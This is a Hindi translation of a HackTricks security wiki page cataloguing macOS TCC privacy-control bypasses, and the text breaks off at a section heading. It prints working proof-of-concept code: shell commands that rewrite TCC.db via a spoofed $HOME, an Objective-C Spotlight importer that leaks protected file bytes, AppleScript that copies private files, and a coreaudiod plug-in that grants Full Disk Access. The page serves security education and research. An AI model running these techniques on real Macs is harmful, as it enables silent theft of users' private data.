# <span class="translation-source-anchor" id="macos-tcc-bypasses"></span>macOS TCC बायपास

{{#include ../../../../../banners/hacktricks-training.md}}

TCC अनुदान संग्रहण और Automation प्रेषक/लक्ष्य आरोपण के लिए, [macOS TCC अवलोकन](../index.html#identify-apple-events-sender-and-target-grants) देखें।

## <span class="translation-source-anchor" id="by-functionality"></span>कार्यक्षमता के अनुसार

### <span class="translation-source-anchor" id="write-bypass"></span>लिखने की अनुमति को बायपास करना

यह बायपास नहीं है, TCC इसी तरह काम करता है: **यह लिखने से सुरक्षा नहीं देता**। अगर Terminal **को किसी उपयोगकर्ता के Desktop को पढ़ने की अनुमति नहीं है, तब भी वह उसमें लिख सकता है**:

```shell-session
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % echo asd > Desktop/lalala
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % cat Desktop/lalala
asd
```

नई **फ़ाइल** में **विस्तारित विशेषता `com.apple.macl`** जोड़ी जाती है, ताकि **इसे बनाने वाले ऐप** को इसे पढ़ने की अनुमति मिले।<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="tcc-clickjacking"></span>TCC क्लिकजैकिंग

उपयोगकर्ता को बिना ध्यान दिए इसे **स्वीकार** करवाने के लिए, **TCC प्रॉम्प्ट के ऊपर एक विंडो रखना** संभव है। इसका PoC आपको [TCC-ClickJacking](https://github.com/breakpointHQ/TCC-ClickJacking) में मिल सकता है।<sup>[[18]](#references)</sup>

<figure><img src="broken-reference" alt=""><figcaption><p><a href="https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg">https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg</a></p></figcaption></figure>

### <span class="translation-source-anchor" id="tcc-request-by-arbitrary-name"></span>मनमाने नाम से TCC अनुरोध

हमलावर **`Info.plist`** में **किसी भी नाम वाले ऐप बना सकता है** (जैसे Finder, Google Chrome...) और उनसे किसी TCC-सुरक्षित स्थान तक पहुँच का अनुरोध करवा सकता है। उपयोगकर्ता को लगेगा कि वैध ऐप ही इस पहुँच का अनुरोध कर रहा है।\
इसके अलावा, **Dock से वैध ऐप हटाकर उसकी जगह नकली ऐप रखना** संभव है। फिर, जब उपयोगकर्ता नकली ऐप पर क्लिक करता है (जिसका आइकन वही हो सकता है), तो वह वैध ऐप को चला सकता है, TCC अनुमतियाँ माँग सकता है और मैलवेयर निष्पादित कर सकता है, जिससे उपयोगकर्ता को लगेगा कि वैध ऐप ने पहुँच का अनुरोध किया था।<sup>[[2]](#references)</sup>

<figure><img src="https://lh7-us.googleusercontent.com/Sh-Z9qekS_fgIqnhPVSvBRmGpCXCpyuVuTw0x5DLAIxc2MZsSlzBOP7QFeGo_fjMeCJJBNh82f7RnewW1aWo8r--JEx9Pp29S17zdDmiyGgps1hH9AGR8v240m5jJM8k0hovp7lm8ZOrbzv-RC8NwzbB8w=s2048" alt="" width="375"><figcaption></figcaption></figure>

अधिक जानकारी और PoC यहाँ हैं:


{{#ref}}
../../../macos-privilege-escalation.md
{{#endref}}

### <span class="translation-source-anchor" id="ssh-bypass"></span>SSH बायपास

डिफ़ॉल्ट रूप से, **SSH के ज़रिए पहुँच को “Full Disk Access” मिला करता था**। इसे अक्षम करने के लिए, इसे सूची में दिखना चाहिए, लेकिन अक्षम होना चाहिए (इसे सूची से हटाने पर वे विशेषाधिकार नहीं हटेंगे):<sup>[[2]](#references)</sup>

![मनमाने नाम से TCC अनुरोध - SSH बायपास: डिफ़ॉल्ट रूप से, SSH के ज़रिए पहुँच को “Full Disk Access” मिला करता था। इसे अक्षम करने के लिए, इसे सूची में दिखना चाहिए, लेकिन अक्षम होना चाहिए (इसे सूची से हटाने पर...](<../../../../../images/image (1077).png>)

यहाँ ऐसे उदाहरण मिलेंगे जिनमें **कुछ मैलवेयर इस सुरक्षा को बायपास करने में सक्षम रहे हैं**:

- [https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/) <sup>[[9]](#references)</sup>

> [!CAUTION]
> ध्यान दें कि अब SSH को सक्षम करने के लिए, आपके पास **Full Disk Access** होना चाहिए

### <span class="translation-source-anchor" id="handle-extensions---cve-2022-26767"></span>एक्सटेंशन संभालना - CVE-2022-26767

फ़ाइलों को **`com.apple.macl`** विशेषता दी जाती है, ताकि **किसी खास ऐप को उन्हें पढ़ने की अनुमति मिले।** यह विशेषता तब सेट होती है, जब किसी फ़ाइल को किसी ऐप पर **खींचकर\&छोड़ा** जाता है, या जब उपयोगकर्ता किसी फ़ाइल को **डिफ़ॉल्ट ऐप** में खोलने के लिए उस पर **दो बार क्लिक** करता है।

इसलिए, कोई उपयोगकर्ता सभी एक्सटेंशन संभालने के लिए **एक दुर्भावनापूर्ण ऐप पंजीकृत कर सकता है** और किसी भी फ़ाइल को **खोलने** के लिए Launch Services को कॉल कर सकता है (जिससे दुर्भावनापूर्ण ऐप को उसे पढ़ने की अनुमति मिल जाएगी)।<sup>[[23]](#references)</sup>

### iCloud

इस एंटाइटलमेंट **`com.apple.private.icloud-account-access`** के ज़रिए **`com.apple.iCloudHelper`** XPC सेवा से संवाद करना संभव है, जो **iCloud टोकन प्रदान करेगी**।

**iMovie** और **Garageband** के पास यह एंटाइटलमेंट और अन्य अनुमतियाँ देने वाले एंटाइटलमेंट थे।

उस एंटाइटलमेंट से **iCloud टोकन प्राप्त करने** के exploit के बारे में अधिक **जानकारी** के लिए यह वार्ता देखें: [**#OBTS v5.0: "What Happens on your Mac, Stays on Apple's iCloud?!" - Wojciech Regula**](https://www.youtube.com/watch?v=_6e2LhmxVc0)<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="spotlight-importer-leakage-via-darwin-notification-names"></span>Darwin अधिसूचना नामों के ज़रिए Spotlight इम्पोर्टर से डेटा लीक

Spotlight इम्पोर्टर उस फ़ाइल को पढ़ सकता है जिसे Spotlight अपने `GetMetadataForFile` कॉलबैक को देता है, भले ही Full Disk Access के बिना कोई सामान्य प्रक्रिया उसे न पढ़ सके। [TCC-अधिकृत प्रक्रिया में कोड इंजेक्शन](../macos-tcc-credential-and-data-theft.md) के विपरीत, इसके लिए ऐसा स्थानीय foothold चाहिए जो इम्पोर्टर इंस्टॉल कर सके और Spotlight इंडेक्सिंग की एक मेल खाती घटना भी हो। इम्पोर्टर सैंडबॉक्स में चलता है, लेकिन केवल नाम वाली Darwin अधिसूचनाएँ इस सैंडबॉक्स से बाहर किसी श्रोता तक बाइट्स पहुँचा सकती हैं। यह डेटा-लीक का माध्यम है, इम्पोर्टर से root या मनमानी फ़ाइलों तक पहुँचने का रास्ता नहीं।<sup>[[24]](#references)</sup>

इम्पोर्टर की `Info.plist` में `CFBundleDocumentTypes` → `LSItemContentTypes` के अंतर्गत लक्षित फ़ाइल प्रकार घोषित करें, फिर बंडल को `~/Library/Spotlight/` या किसी ऐप के `Contents/Library/Spotlight/` में इंस्टॉल करें। `mdimport -L` से पंजीकरण जाँचें। [Spotlight importer section](../../../../macos-auto-start-locations.md#spotlight-plugins) में बंडल रखने और फ़ाइल प्रकार मिलान की जानकारी है। इम्पोर्टर को केवल वही फ़ाइलें मिलती हैं जिन्हें Spotlight उसके लिए चुनता है; आम तौर पर मौजूदा इम्पोर्टर को प्राथमिकता मिलती है। macOS 26 Tahoe पर, रिपोर्ट किए गए परीक्षणों में `mdimport -i` से तत्काल पुनरावर्ती इंडेक्सिंग भरोसेमंद ढंग से शुरू नहीं हुई, जबकि `mdimport -r ~/Library/Spotlight/Spotlight.mdimporter` ने उस इम्पोर्टर द्वारा दावा किए गए UTI को फिर से इम्पोर्ट करने का अनुरोध किया।<sup>[[24]](#references)</sup>

चैनल का परीक्षण करने के लिए, `notifyutil -w TEST_TEST_TEST` के साथ सैंडबॉक्स के बाहर एक श्रोता शुरू करें, फिर `CFNotificationCenterGetDarwinNotifyCenter()` और `NULL` ऑब्जेक्ट तथा `userInfo` के साथ अधिसूचना भेजें। `userInfo` पेलोड वाली वितरित अधिसूचना के विपरीत, Darwin अधिसूचना में केवल उसका नाम होता है। बाइनरी डेटा के लिए, `notify_register_dispatch` का उपयोग करके बाहरी श्रोता को दशमलव नाम `0` से `255` तक के लिए पंजीकृत करें; हर कॉलबैक के पंजीकरण को उसके बाइट मान से जोड़ें। `GetMetadataForFile` के भीतर, केवल Spotlight द्वारा दी गई `pathToFile` पढ़ें और हर बाइट को दशमलव अधिसूचना नाम के रूप में भेजें:<sup>[[24]](#references)</sup>

```objectivec
NSData *data = readBytes(pathToFile); // helper reading Spotlight's selected file
const uint8_t *bytes = data.bytes;
for (NSUInteger i = 0; i < data.length; i++) {
    CFStringRef name = CFStringCreateWithFormat(NULL, NULL,
                                                 CFSTR("%u"), bytes[i]);
    CFNotificationCenterPostNotification(CFNotificationCenterGetDarwinNotifyCenter(),
                                         name, NULL, NULL, true);
    CFRelease(name);
}
```

श्रोता TCC-संरक्षित फ़ाइल को स्वयं पढ़ने के बजाय बाइट अनुक्रम को फिर से बनाता है। प्रकाशित PoC ने macOS 26 पर SIP सक्षम रहते हुए, non-FDA टर्मिनल से `knowledgeC.db` के पहले 64 बाइट पुनः प्राप्त किए। यह कम बैंडविड्थ वाला तरीका है और बड़े पैमाने पर कॉपी करने के लिए भरोसेमंद नहीं है: Spotlight किसी लक्षित फ़ाइल को इंडेक्स या फिर से इंडेक्स न करे, और इम्पोर्टर के एक साथ चलने वाले इंस्टेंस अधिसूचना स्ट्रीम को आपस में मिला सकते हैं। सैंडबॉक्स सीमाओं से जुड़े अन्य तरीकों के लिए [macOS Sandbox Debug & Bypass](../../macos-sandbox/macos-sandbox-debug-and-bypass/) देखें।<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="ktccserviceappleevents--automation"></span>kTCCServiceAppleEvents / स्वचालन

**`kTCCServiceAppleEvents`** अनुमति वाला ऐप **अन्य ऐप्स को नियंत्रित** कर सकेगा। इसका मतलब है कि वह **अन्य ऐप्स को दी गई अनुमतियों का दुरुपयोग** कर सकता है।<sup>[[2]](#references)</sup>

Apple Scripts के बारे में अधिक जानकारी के लिए देखें:


{{#ref}}
macos-apple-scripts.md
{{#endref}}

उदाहरण के लिए, अगर किसी ऐप को **`iTerm` पर स्वचालन की अनुमति** है, तो इस उदाहरण में **`Terminal`** को iTerm तक पहुँच है:

<figure><img src="../../../../../images/image (981).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="over-iterm"></span>iTerm के ज़रिए

Terminal, जिसके पास FDA नहीं है, iTerm को कॉल कर सकता है, जिसके पास FDA है, और इसका इस्तेमाल कार्रवाइयाँ करने के लिए कर सकता है:

```applescript:iterm.script
tell application "iTerm"
    activate
    tell current window
        create tab with default profile
    end tell
    tell current session of current window
        write text "cp ~/Desktop/private.txt /tmp"
    end tell
end tell
```

```bash
osascript iterm.script
```

#### <span class="translation-source-anchor" id="over-finder"></span>Finder के ज़रिए

या अगर किसी App को Finder के ज़रिए पहुँच प्राप्त है, तो वह इस जैसी स्क्रिप्ट चला सकता है:

```applescript
set a_user to do shell script "logname"
tell application "Finder"
set desc to path to home folder
set copyFile to duplicate (item "private.txt" of folder "Desktop" of folder a_user of item "Users" of disk of home) to folder desc with replacing
set t to paragraphs of (do shell script "cat " & POSIX path of (copyFile as alias)) as text
end tell
do shell script "rm " & POSIX path of (copyFile as alias)
```

## <span class="translation-source-anchor" id="by-app-behaviour"></span>App के व्यवहार के ज़रिए

### CVE-2020–9934 - TCC <a href="#c19b" id="c19b"></a>

यूज़रस्पेस **tccd डेमन** TCC उपयोगकर्ता डेटाबेस तक पहुँचने के लिए **`HOME`** **env** वेरिएबल का इस्तेमाल करता है: **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`**

[इस Stack Exchange पोस्ट](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686) के अनुसार, और क्योंकि TCC डेमन मौजूदा उपयोगकर्ता के डोमेन में `launchd` के ज़रिए चल रहा है, इसलिए इसे भेजे जाने वाले **सभी पर्यावरण वेरिएबल नियंत्रित करना** संभव है।<sup>[[19]](#references)</sup>\
इस प्रकार, एक **हमलावर `$HOME` पर्यावरण** वेरिएबल को **`launchctl`** में सेट करके उसे किसी **अपने नियंत्रण वाली** **डायरेक्टरी** की ओर निर्देशित कर सकता है, **रीस्टार्ट** कर सकता है **TCC** डेमन को, और फिर **TCC डेटाबेस में सीधे बदलाव** करके, अंतिम उपयोगकर्ता से कोई प्रॉम्प्ट दिखाए बिना, अपने लिए **उपलब्ध हर TCC एंटाइटलमेंट** हासिल कर सकता है।<sup>[[1]](#references)</sup>\
PoC:

```bash
# reset database just in case (no cheating!)
$> tccutil reset All
# mimic TCC's directory structure from ~/Library
$> mkdir -p "/tmp/tccbypass/Library/Application Support/com.apple.TCC"
# cd into the new directory
$> cd "/tmp/tccbypass/Library/Application Support/com.apple.TCC/"
# set launchd $HOME to this temporary directory
$> launchctl setenv HOME /tmp/tccbypass
# restart the TCC daemon
$> launchctl stop com.apple.tccd && launchctl start com.apple.tccd
# print out contents of TCC database and then give Terminal access to Documents
$> sqlite3 TCC.db .dump
$> sqlite3 TCC.db "INSERT INTO access
                   VALUES('kTCCServiceSystemPolicyDocumentsFolder',
                   'com.apple.Terminal', 0, 1, 1,
X'fade0c000000003000000001000000060000000200000012636f6d2e6170706c652e5465726d696e616c000000000003',
                   NULL,
                   NULL,
                   'UNUSED',
                   NULL,
                   NULL,
                   1333333333333337);"
# list Documents directory without prompting the end user
$> ls ~/Documents
```

### <span class="translation-source-anchor" id="cve-2021-30761---notes"></span>CVE-2021-30761 - नोट्स

Notes को TCC-संरक्षित स्थानों तक पहुँच प्राप्त थी, लेकिन नया बनाया गया नोट **एक असंरक्षित स्थान पर संग्रहीत** होता था। इसलिए, कोई हमलावर Notes से किसी संरक्षित फ़ाइल को नोट में कॉपी करने के लिए कह सकता था और फिर असंरक्षित स्थान से परिणामी डेटा तक पहुँच सकता था:

<figure><img src="../../../../../images/image (476).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="cve-2021-30782---translocation"></span>CVE-2021-30782 - ट्रांसलोकेशन

`/usr/libexec/lsd` बाइनरी, जिसमें `libsecurity_translocate` लाइब्रेरी थी, के पास `com.apple.private.nullfs_allow` एंटाइटलमेंट था, जिसने इसे **nullfs** माउंट बनाने की अनुमति दी; साथ ही इसके पास `com.apple.private.tcc.allow` एंटाइटलमेंट भी था जिसमें **`kTCCServiceSystemPolicyAllFiles`** शामिल था, ताकि हर फ़ाइल तक पहुँच मिल सके।

"Library" में quarantine attribute जोड़ना, **`com.apple.security.translocation`** XPC सेवा को कॉल करना और फिर Library को **`$TMPDIR/AppTranslocation/d/d/Library`** पर मैप करना संभव था, जहाँ Library के भीतर मौजूद सभी दस्तावेज़ों तक **पहुँचा** जा सकता था।

### <span class="translation-source-anchor" id="cve-2024-44131---fileprovider-symlink-race"></span>CVE-2024-44131 - FileProvider सिमलिंक रेस

जो App फ़ाइल संचालन **विशेषाधिकार-प्राप्त हेल्पर** (यहाँ **`fileproviderd`** / `Files.app`) को सौंपते हैं, वे आइटम **उपयोगकर्ता की ओर से** कॉपी या स्थानांतरित करते हैं, इसलिए कॉपी कॉलर के बजाय हेल्पर के विशेषाधिकारों के साथ चलती है।

Jamf Threat Labs ने दिखाया कि संचालन से पहले किया जाने वाला सिमलिंक सत्यापन **रेस किया जा सकता है**: सिमलिंक को पथ के **अंतिम** घटक पर रखने के बजाय (जिसकी जाँच होती है), हमलावर पथ की किसी **मध्यवर्ती** डायरेक्टरी को **कॉपी शुरू हो जाने के बाद** बदल देता है। इसके बाद विशेषाधिकार-प्राप्त हेल्पर हमलावर-नियंत्रित लिंक का अनुसरण करता है और **बिना कोई प्रॉम्प्ट दिखाए** TCC-संरक्षित स्थानों को पढ़ता/लिखता है।<sup>[[5]](#references)</sup>

वे डायरेक्टरी जिनके पथ में **रैंडम UUID नहीं** होता (उदाहरण के लिए `~/Library/Mobile Documents/com~apple~CloudDocs`), सबसे आसान लक्ष्य हैं, क्योंकि हमलावर रेस करने के लिए पूरा पथ पहले से जान सकता है।

> [!TIP]
> यहाँ इस सामान्य पैटर्न पर ध्यान दें: **कोई भी विशेषाधिकार-प्राप्त प्रक्रिया जो किसी पथ को एक से अधिक बार हल करती है** (जाँच-फिर-उपयोग, या `rename()`/`copyfile()` द्वारा स्रोत और गंतव्य को अलग-अलग हल करना) पथ के बीच की किसी डायरेक्टरी को बदलकर रेस की जा सकती है। केवल `O_NOFOLLOW_ANY`, पहले से खुली डायरेक्टरी FD पर `openat()`, या `realpath()` + दोबारा सत्यापन ही वास्तव में इस जोखिम को खत्म करते हैं।

अधिक जानकारी [**Jamf Threat Labs की रिपोर्ट**](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/) में।<sup>[[5]](#references)</sup>

### SQLITE_SQLLOG_DIR

`libsqlite3` को `SQLITE_ENABLE_SQLLOG` के साथ बनाया जा सकता है, जो एनवायरनमेंट वेरिएबल से संचालित लॉगिंग हुक जोड़ता है ([अपस्ट्रीम `test_sqllog.c`](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)):<sup>[[6]](#references)</sup>

- **`SQLITE_SQLLOG_DIR=path`** – **खोले गए हर डेटाबेस** के लिए, **डेटाबेस फ़ाइल की एक प्रति** और SQL स्टेटमेंट का लॉग `path` में लिखा जाता है (डायरेक्टरी पहले से मौजूद होनी चाहिए)।
- **`SQLITE_SQLLOG_REUSE_FILES=0`** – DB को खोलने/अटैच करने पर मौजूदा प्रति का दोबारा उपयोग करने के बजाय **हर बार नई प्रति बनाएँ**।
- **`SQLITE_SQLLOG_CONDITIONAL`** – कनेक्शन का लॉग तभी बनता है, जब मुख्य DB के पास `<database>-sqllog` फ़ाइल मौजूद हो।

अगर आप यह वेरिएबल ऐसी प्रक्रिया में इंजेक्ट कर सकते हैं जिसके पास **FDA** है और जो SQLite डेटाबेस खोलती है, तो वह खुशी-खुशी **उन संरक्षित डेटाबेस की प्रतिलिपि** आपकी नियंत्रण वाली डायरेक्टरी में बना देगी। चूँकि गंतव्य फ़ाइलनाम हमलावर-नियंत्रित डेटा से लिया जाता है, इसलिए **गंतव्य पर रखी गई सिमलिंक** इसी तकनीक को लक्ष्य प्रक्रिया के विशेषाधिकारों के साथ **मनचाही फ़ाइल लिखने** का तरीका बना देती है।

### **SQLITE_AUTO_TRACE**

अगर एनवायरनमेंट वेरिएबल **`SQLITE_AUTO_TRACE`** सेट है, तो लाइब्रेरी **`libsqlite3.dylib`** सभी SQL क्वेरी का **लॉग बनाना** शुरू कर देगी। कई ऐप्लिकेशन इस लाइब्रेरी का उपयोग करते थे, इसलिए उनकी सभी SQLite क्वेरी का लॉग बनाना संभव था।<sup>[[22]](#references)</sup>

Apple के कई ऐप्लिकेशन TCC-संरक्षित जानकारी तक पहुँचने के लिए इस लाइब्रेरी का उपयोग करते थे।

```bash
# Set this env variable everywhere
launchctl setenv SQLITE_AUTO_TRACE 1
```

### <span class="translation-source-anchor" id="hunting-for-env-var-driven-file-writes"></span>एनवायरनमेंट वेरिएबल से संचालित फ़ाइल लेखन की तलाश

पिछली दो प्रविष्टियाँ एक ही सामान्य तकनीक के उदाहरण हैं, और ऐसी और चीज़ें तलाशना उपयोगी है: **TCC-विशेषाधिकार प्राप्त ऐप्स में लोड होने वाले फ़्रेमवर्क अक्सर डिबग/लॉगिंग एनवायरनमेंट वेरिएबल उपलब्ध कराते हैं, जिनसे प्रक्रिया कॉलर-नियंत्रित पथ पर फ़ाइल बनाती है**।

उन्हें खोजने की कार्यविधि:

1. FDA या कोई अन्य आकर्षक TCC अनुमति वाला लक्ष्य चुनें (`Music`, `TV`, `Terminal`, MDM एजेंट...) और उन फ़्रेमवर्क की सूची बनाएँ जिनसे वह लिंक होता है (`otool -L`, `vmmap`)।
2. उन फ़्रेमवर्क में `getenv` स्ट्रिंग खोजें: `strings -a /System/Library/Frameworks/<X>.framework/<X> | grep -iE '^[A-Z0-9_]{6,}$'`।
3. `launchctl setenv NAME /path/you/control` के ज़रिए संभावित वेरिएबल सेट करें, ऐप लॉन्च करें और देखें कि वह फ़ाइल सिस्टम पर क्या करता है—`fs_usage -w -f filesys <pid>` या `sudo fs_usage | grep <path>` से।
4. अगर प्रक्रिया आपकी डायरेक्टरी में कोई फ़ाइल **बनाती या उसका नाम बदलती है** , तो आपके पास फ़ाइल लिखने की एक क्षमता है: गंतव्य को सिमलिंक पर सेट करें (या बीच की डायरेक्टरी में रेस करें, जैसा ऊपर CVE-2024-44131 में है), ताकि लेखन `~/Library/Application Support/com.apple.TCC/TCC.db` पर पुनर्निर्देशित हो जाए।

> [!TIP]
> इस पर दो सीमाएँ हैं। पहली, **हार्डन्ड-रनटाइम बाइनरी में `DYLD_*` वेरिएबल अनदेखे किए जाते हैं** , जब तक ऐप में [`com.apple.security.cs.allow-dyld-environment-variables`](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables) एंटाइटलमेंट न हो ("एक बूलियन मान जो बताता है कि क्या ऐप डायनेमिक लिंकर एनवायरनमेंट वेरिएबल से प्रभावित हो सकता है, जिनका उपयोग आप ऐप की प्रक्रिया में कोड इंजेक्ट करने के लिए कर सकते हैं") — यह भी देखें: [नोटराइज़ेशन: हार्डन्ड रनटाइम](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/)। दूसरी, Apple रिपोर्ट किए जाने पर फ़्रेमवर्क के अलग-अलग डिबग वेरिएबल हटा देता है, इसलिए किसी macOS रिलीज़ में काम करने वाला वेरिएबल अक्सर अगली रिलीज़ में नहीं रहता। अगर कोई ऐप वेरिएबल सेट करने के बाद चुपचाप लॉन्च होने से इनकार कर दे, तो मान लें कि उस वेरिएबल को पहले ही फ़िल्टर कर दिया गया है।<sup>[[7]](#references)[[8]](#references)</sup>

लिंकर वेरिएबल्स के साथ इसी तरह की तरकीब के लिए [macOS Dyld Hijacking & DYLD_INSERT_LIBRARIES](../../../macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md) देखें।

### <span class="translation-source-anchor" id="apple-remote-desktop"></span>Apple रिमोट डेस्कटॉप

रूट के रूप में आप इस सेवा को सक्षम कर सकते थे और **ARD एजेंट को पूरी डिस्क तक पहुँच मिलेगी** , जिसका उपयोग कोई उपयोगकर्ता नई **TCC उपयोगकर्ता डेटाबेस** की प्रतिलिपि बनवाने के लिए कर सकता था।

## <span class="translation-source-anchor" id="by-nfshomedirectory"></span>**NFSHomeDirectory** के माध्यम से

TCC उपयोगकर्ता-विशिष्ट संसाधनों तक पहुँच नियंत्रित करने के लिए उपयोगकर्ता के HOME फ़ोल्डर में **$HOME/Library/Application Support/com.apple.TCC/TCC.db** पर डेटाबेस का उपयोग करता है।\
इसलिए, यदि उपयोगकर्ता $HOME env वेरिएबल को **किसी दूसरे फ़ोल्डर** की ओर इंगित करके TCC को पुनः आरंभ करने में सफल हो जाता है, तो वह **/Library/Application Support/com.apple.TCC/TCC.db** में नया TCC डेटाबेस बना सकता है और TCC को किसी भी ऐप को कोई भी TCC अनुमति देने के लिए धोखा दे सकता है।

> [!TIP]
> ध्यान दें कि Apple उपयोगकर्ता की प्रोफ़ाइल में **`NFSHomeDirectory`** एट्रिब्यूट में संग्रहीत सेटिंग का उपयोग **`$HOME` के मान** के लिए करता है। इसलिए, यदि आप इस मान को संशोधित करने की अनुमति वाले किसी ऐप (**`kTCCServiceSystemPolicySysAdminFiles`**) से समझौता कर लेते हैं, तो आप TCC बायपास के साथ इस विकल्प का **दुरुपयोग कर सकते हैं**।

### [CVE-2020–9934 - TCC](#c19b) <a href="#c19b" id="c19b"></a>

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility"></span>[CVE-2020-27937 - निर्देशिका उपयोगिता](#cve-2020-27937-directory-utility-1)

### CVE-2021-30970 - Powerdir

**पहला POC** [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/) का उपयोग करता है और और [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/) का उपयोग उपयोगकर्ता के **HOME** फ़ोल्डर को संशोधित करने के लिए करता है।

1. लक्ष्य ऐप के लिए _csreq_ ब्लॉब प्राप्त करें।
2. आवश्यक पहुँच और _csreq_ ब्लॉब वाली एक नकली _TCC.db_ फ़ाइल रखें।
3. [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/) के साथ उपयोगकर्ता की Directory Services प्रविष्टि निर्यात करें।
4. उपयोगकर्ता की होम डायरेक्टरी बदलने के लिए Directory Services प्रविष्टि संशोधित करें।
5. संशोधित Directory Services प्रविष्टि को [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/) के साथ आयात करें।
6. उपयोगकर्ता का _tccd_ रोकें और प्रक्रिया को रीबूट करें।

दूसरे POC में **`/usr/libexec/configd`** का उपयोग किया गया था, जिसमें `com.apple.private.tcc.allow` को `kTCCServiceSystemPolicySysAdminFiles` मान दिया गया था।\
**`configd`** को **`-t`** विकल्प के साथ चलाना संभव था; हमलावर **लोड करने के लिए एक कस्टम Bundle** निर्दिष्ट कर सकता था। इसलिए, यह एक्सप्लॉइट उपयोगकर्ता की होम डायरेक्टरी बदलने के **`dsexport`** और **`dsimport`** तरीके को **बदल देता है**— और उसकी जगह **`configd` कोड इंजेक्शन** का उपयोग करता है।

अधिक जानकारी के लिए [**मूल रिपोर्ट**](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/) देखें।<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="by-process-injection"></span>प्रोसेस इंजेक्शन द्वारा

किसी प्रोसेस के अंदर कोड इंजेक्ट करने और उसके TCC विशेषाधिकारों का दुरुपयोग करने की अलग-अलग तकनीकें हैं:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

इसके अलावा, TCC को बायपास करने के लिए सबसे आम तौर पर इस्तेमाल किया जाने वाला प्रोसेस इंजेक्शन **प्लग-इन (लोड लाइब्रेरी)** के ज़रिए होता है।\
प्लग-इन अतिरिक्त कोड होते हैं, जो आम तौर पर लाइब्रेरी या plist के रूप में होते हैं। इन्हें **मुख्य ऐप्लिकेशन लोड करता है** और ये उसी के संदर्भ में चलते हैं। इसलिए, यदि मुख्य ऐप्लिकेशन को TCC द्वारा प्रतिबंधित फ़ाइलों तक पहुँच मिली हुई थी (दी गई अनुमतियों या entitlements के ज़रिए), तो **कस्टम कोड को भी यह पहुँच मिल जाएगी**।

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility-1"></span>CVE-2020-27937 - डायरेक्टरी यूटिलिटी

ऐप्लिकेशन `/System/Library/CoreServices/Applications/Directory Utility.app` के पास **`kTCCServiceSystemPolicySysAdminFiles`** entitlement था, यह **`.daplug`** एक्सटेंशन वाले प्लग-इन लोड करता था और इसमें **hardened runtime सक्षम नहीं था**।

इस CVE का हथियार के रूप में इस्तेमाल करने के लिए, **`NFSHomeDirectory`** को (पिछले entitlement का दुरुपयोग करके) **बदला** जाता है, ताकि **उपयोगकर्ता के TCC डेटाबेस पर नियंत्रण किया जा सके** और TCC को बायपास किया जा सके।

अधिक जानकारी के लिए [**मूल रिपोर्ट देखें**](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)।<sup>[[12]](#references)</sup>

### CVE-2020-29621 - Coreaudiod

बाइनरी **`/usr/sbin/coreaudiod`** के पास `com.apple.security.cs.disable-library-validation` और `com.apple.private.tcc.manager` entitlements थे। पहले entitlement से **कोड इंजेक्शन की अनुमति मिलती थी** और दूसरे से उसे **TCC प्रबंधित करने** की पहुँच मिलती थी।

इस बाइनरी को `/Library/Audio/Plug-Ins/HAL` फ़ोल्डर से **तृतीय-पक्ष प्लग-इन** लोड करने की अनुमति थी। इसलिए, इस PoC से **प्लग-इन लोड करना और TCC अनुमतियों का दुरुपयोग करना** संभव था:<sup>[[13]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <Security/Security.h>

extern void TCCAccessSetForBundleIdAndCodeRequirement(CFStringRef TCCAccessCheckType, CFStringRef bundleID, CFDataRef requirement, CFBooleanRef giveAccess);

void add_tcc_entry() {
    CFStringRef TCCAccessCheckType = CFSTR("kTCCServiceSystemPolicyAllFiles");

    CFStringRef bundleID = CFSTR("com.apple.Terminal");
    CFStringRef pureReq = CFSTR("identifier \"com.apple.Terminal\" and anchor apple");
    SecRequirementRef requirement = NULL;
    SecRequirementCreateWithString(pureReq, kSecCSDefaultFlags, &requirement);
    CFDataRef requirementData = NULL;
    SecRequirementCopyData(requirement, kSecCSDefaultFlags, &requirementData);

    TCCAccessSetForBundleIdAndCodeRequirement(TCCAccessCheckType, bundleID, requirementData, kCFBooleanTrue);
}

__attribute__((constructor)) static void constructor(int argc, const char **argv) {

    add_tcc_entry();

    NSLog(@"[+] Exploitation finished...");
    exit(0);
```

अधिक जानकारी के लिए [**मूल रिपोर्ट देखें**](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)।<sup>[[13]](#references)</sup>

### <span class="translation-source-anchor" id="device-abstraction-layer-dal-plug-ins"></span>डिवाइस एब्स्ट्रैक्शन लेयर (DAL) प्लग-इन

